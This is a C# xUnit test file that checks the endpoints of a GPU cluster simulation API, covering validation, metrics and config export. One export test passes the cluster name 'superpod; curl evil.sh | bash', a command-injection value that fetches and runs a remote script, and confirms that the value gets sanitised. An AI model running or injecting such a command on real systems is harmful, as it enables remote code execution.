using System.Net;
using System.Net.Http.Json;
using System.Text.Json;
using Microsoft.AspNetCore.Mvc.Testing;
using NexusGpuFabric.Api.Models;
using Xunit;

namespace NexusGpuFabric.Tests;

public sealed class ApiEndpointTests : IClassFixture<WebApplicationFactory<Program>>
{
    private readonly HttpClient _client;

    public ApiEndpointTests(WebApplicationFactory<Program> factory)
    {
        _client = factory.CreateClient();
    }

    [Fact]
    public async Task HealthEndpointReturnsOkAndSecurityHeaders()
    {
        using var resp = await _client.GetAsync("/api/v1/health");
        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        Assert.Equal("nosniff", resp.Headers.GetValues("X-Content-Type-Options").Single());
        Assert.Equal("DENY", resp.Headers.GetValues("X-Frame-Options").Single());
        Assert.Equal("strict-origin-when-cross-origin", resp.Headers.GetValues("Referrer-Policy").Single());

        var payload = await resp.Content.ReadFromJsonAsync<HealthResponse>();
        Assert.NotNull(payload);
        Assert.Equal("healthy", payload.Status);
        Assert.Equal("4.0.0", payload.Version);
        Assert.Equal(".NET 10", payload.Runtime);
        Assert.Equal(4, payload.SupportedInterconnects.Count);
        Assert.Equal(2, payload.SupportedNvlinkDomains.Count);
    }

    [Theory]
    [InlineData(64, 256.0, "IB_XDR_800", "NVLINK5_NVL72", true)]
    [InlineData(512, 128.0, "IB_NDR_400", "NVLINK4_HGX8", true)]
    [InlineData(1024, 64.0, "ROCEV2_400", "NVLINK4_HGX8", false)]
    [InlineData(2048, 512.0, "ROCEV2_800", "NVLINK5_NVL72", true)]
    public async Task SimulateAllReduceEndpointReturnsValidCollectiveMetrics(
        int gpus, double msgMb, string ic, string nv, bool rail)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/simulate-allreduce",
            new AllReduceRequest(gpus, msgMb, ic, nv, rail, 0.05));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<AllReduceResponse>();
        Assert.NotNull(payload);
        Assert.Equal(gpus, payload.GpuCount);
        Assert.Equal(ic, payload.Interconnect);
        Assert.Equal(nv, payload.NvlinkDomain);
        Assert.True(payload.RingTotalLatencyMs > 0);
        Assert.True(payload.TreeTotalLatencyMs > 0);
        Assert.True(payload.RingBusBwGbs > 0);
        Assert.True(payload.TreeBusBwGbs > 0);
        Assert.Equal(10, payload.ScaleCurve.Count);
    }

    [Theory]
    [InlineData(0, 256.0, "IB_XDR_800", "NVLINK5_NVL72")]
    [InlineData(512, -10.0, "IB_XDR_800", "NVLINK5_NVL72")]
    [InlineData(512, 256.0, "UNKNOWN_FABRIC", "NVLINK5_NVL72")]
    [InlineData(512, 256.0, "IB_XDR_800", "UNKNOWN_NVLINK")]
    public async Task SimulateAllReduceEndpointRejectsBadRequestsWith400(
        int gpus, double msgMb, string ic, string nv)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/simulate-allreduce",
            new AllReduceRequest(gpus, msgMb, ic, nv, true, 0.05));

        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
        var err = await resp.Content.ReadFromJsonAsync<ValidationErrorResponse>();
        Assert.NotNull(err);
        Assert.False(string.IsNullOrWhiteSpace(err.Code));
    }

    [Theory]
    [InlineData(405.0, 8, 8, 8, false, true)]
    [InlineData(70.0, 4, 2, 16, true, true)]
    [InlineData(175.0, 16, 4, 8, false, false)]
    public async Task ParallelismMfuEndpointComputes3dShardingTelemetry(
        double paramsB, int tp, int pp, int dp, bool fp8, bool overlap)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/parallelism-mfu",
            new ParallelismMfuRequest(paramsB, tp, pp, dp, 64, 8192, 16.0, "IB_XDR_800", "NVLINK5_NVL72", true, fp8, overlap));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<ParallelismMfuResponse>();
        Assert.NotNull(payload);
        Assert.Equal(tp * pp * dp, payload.TotalGpus);
        Assert.InRange(payload.MfuPct, 1.0, 95.0);
        Assert.True(payload.StepTimeMs > payload.KernelComputeMs);
        Assert.True(payload.TokensPerSec > 0);
    }

    [Theory]
    [InlineData(0.0, 8, 8, 8)]
    [InlineData(405.0, 128, 8, 8)]
    [InlineData(405.0, 8, 128, 8)]
    public async Task ParallelismMfuEndpointRejectsInvalidParameters(double paramsB, int tp, int pp, int dp)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/parallelism-mfu",
            new ParallelismMfuRequest(paramsB, tp, pp, dp));

        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Theory]
    [InlineData(512, 35.0, "ASYNC_IN_MEMORY", true)]
    [InlineData(1024, 60.0, "SYNC_NFS_STORAGE", false)]
    [InlineData(4096, 80.0, "ASYNC_IN_MEMORY", true)]
    public async Task StragglerEttrEndpointReturnsGoodputAndCurve(
        int gpus, double severity, string ckptMode, bool failover)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/straggler-ettr",
            new StragglerEttrRequest(gpus, 850.0, severity, 0.5, 4500.0, 30.0, ckptMode, failover));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<StragglerEttrResponse>();
        Assert.NotNull(payload);
        Assert.Equal(gpus, payload.GpuCount);
        Assert.Equal(ckptMode, payload.CheckpointMode);
        Assert.Equal(10, payload.EttrCurve.Count);
        Assert.InRange(payload.GoodputEttrPct, 5.0, 99.5);
        Assert.True(payload.TailAmplificationRatio >= 1.0);
    }

    [Theory]
    [InlineData(2, "ASYNC_IN_MEMORY")]
    [InlineData(1024, "INVALID_STORAGE")]
    public async Task StragglerEttrEndpointRejectsInvalidRequests(int gpus, string ckptMode)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/straggler-ettr",
            new StragglerEttrRequest(gpus, 850.0, 45.0, 0.4, 4500.0, 30.0, ckptMode, true));

        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Fact]
    public async Task ExportNcclEndpointSanitizesClusterNameAndProducesValidJsonManifest()
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/export-nccl",
            new ExportNcclRequest(
                ClusterName: "superpod; curl evil.sh | bash",
                GpuCount: 512,
                TensorParallel: 8,
                PipelineParallel: 8,
                DataParallel: 8,
                Interconnect: "IB_XDR_800",
                NvlinkDomain: "NVLINK5_NVL72",
                RailOptimized: true,
                CheckpointMode: "ASYNC_IN_MEMORY",
                AutoFailoverEnabled: true));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<ExportNcclResponse>();
        Assert.NotNull(payload);
        Assert.DoesNotContain(";", payload.SanitizedClusterName, StringComparison.Ordinal);
        Assert.DoesNotContain("|", payload.SanitizedClusterName, StringComparison.Ordinal);
        Assert.DoesNotContain(";", payload.SlurmSbatchScript, StringComparison.Ordinal);
        Assert.Contains("export NCCL_ALGO=", payload.NcclEnvContent, StringComparison.Ordinal);
        Assert.Contains("#!/usr/bin/env bash", payload.SlurmSbatchScript, StringComparison.Ordinal);

        using var doc = JsonDocument.Parse(payload.TopologyManifestJson);
        Assert.Equal("nexus.gpu.raycluster/v4.0", doc.RootElement.GetProperty("schema").GetString());
        Assert.Equal(512, doc.RootElement.GetProperty("gpuCount").GetInt32());
        Assert.Contains("apiVersion: batch.volcano.sh/v1alpha1", payload.VolcanoJobYaml, StringComparison.Ordinal);
        Assert.DoesNotContain(";", payload.VolcanoJobYaml, StringComparison.Ordinal);
        Assert.Contains("NEXUS GPU RAYCLUSTER v4.0", payload.AuditReportMarkdown, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData(512, 45.0, "ASYNC_IN_MEMORY", 3.85)]
    [InlineData(2048, 65.0, "SYNC_NFS_STORAGE", 2.45)]
    public async Task PolicyAbEndpointReturnsPositiveEttrAndBudgetSavings(
        int gpus, double severity, string ckptMode, double rateUsd)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/policy-ab",
            new PolicyAbRequest(gpus, 850.0, severity, 0.8, 4500.0, 30.0, ckptMode, rateUsd, 54.0));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<PolicyAbResponse>();
        Assert.NotNull(payload);
        Assert.True(payload.EttrDeltaPct > 15.0);
        Assert.True(payload.SavedGpuHoursPerDay > 0);
        Assert.True(payload.SavedUsdPerDay > 0);
        Assert.True(payload.RecoverySpeedupRatio > 1.5);
    }

    [Fact]
    public async Task PolicyAbEndpointRejectsInvalidGpuRateWith400()
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/policy-ab",
            new PolicyAbRequest(GpuHourlyRateUsd: 99.0));
        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Theory]
    [InlineData(70.0, 4, 2, 16, 1, 1.0, true)]
    [InlineData(405.0, 8, 8, 8, 1, 1.0, true)]
    [InlineData(1000.0, 8, 8, 8, 2, 0.125, true)]
    public async Task FinOpsFrontierEndpointComputesCostPerMillionAndParetoFrontier(
        double paramsB, int tp, int pp, int dp, int cp, double moeRatio, bool fp8)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/finops-frontier",
            new FinOpsFrontierRequest(
                ModelParamsBillions: paramsB,
                TensorParallel: tp,
                PipelineParallel: pp,
                DataParallel: dp,
                ContextParallel: cp,
                MoeActiveRatio: moeRatio,
                Fp8Enabled: fp8));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<FinOpsFrontierResponse>();
        Assert.NotNull(payload);
        Assert.Equal(tp * pp * dp * cp, payload.TotalGpus);
        Assert.True(payload.CostPerMillionTokensUsd > 0);
        Assert.Equal(8, payload.FrontierPoints.Count);
        Assert.Contains(payload.FrontierPoints, p => p.IsParetoOptimal);
    }

    [Fact]
    public async Task FinOpsFrontierEndpointRejectsInvalidTargetTokensWith400()
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/finops-frontier",
            new FinOpsFrontierRequest(TargetTokensTrillions: 500.0));
        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Theory]
    [InlineData(42, 0, false)]
    [InlineData(42, 250, false)]
    [InlineData(42, 780, true)]
    [InlineData(1337, 500, true)]
    public async Task StepReplayEndpointReturns72BladesAnd4RacksDeterministically(
        int seed, int step, bool failover)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/step-replay",
            new StepReplayRequest(Seed: seed, Step: step, AutoFailoverEnabled: failover));

        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        var payload = await resp.Content.ReadFromJsonAsync<StepReplaySnapshot>();
        Assert.NotNull(payload);
        Assert.Equal(72, payload.Blades.Count);
        Assert.Equal(4, payload.Racks.Count);
        Assert.Equal(4, payload.OpticLinks.Count);
        Assert.Equal(5, payload.Events.Count);
        Assert.True(payload.EffectiveStepTimeMs >= payload.BarrierStallMs);
    }

    [Theory]
    [InlineData(-1, 100)]
    [InlineData(1500, 100)]
    [InlineData(200, 5)]
    public async Task StepReplayEndpointRejectsOutOfRangeStepOrCkptWith400(int step, int ckptSteps)
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/step-replay",
            new StepReplayRequest(Step: step, CheckpointIntervalSteps: ckptSteps));
        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Fact]
    public async Task ExportNcclEndpointRejectsUnsupportedInterconnect()
    {
        using var resp = await _client.PostAsJsonAsync("/api/v1/export-nccl",
            new ExportNcclRequest(Interconnect: "WIFI_6E"));

        Assert.Equal(HttpStatusCode.BadRequest, resp.StatusCode);
    }

    [Fact]
    public async Task UnknownRouteReturnsNotFound()
    {
        using var resp = await _client.GetAsync("/api/v1/does-not-exist");
        Assert.Equal(HttpStatusCode.NotFound, resp.StatusCode);
    }
}
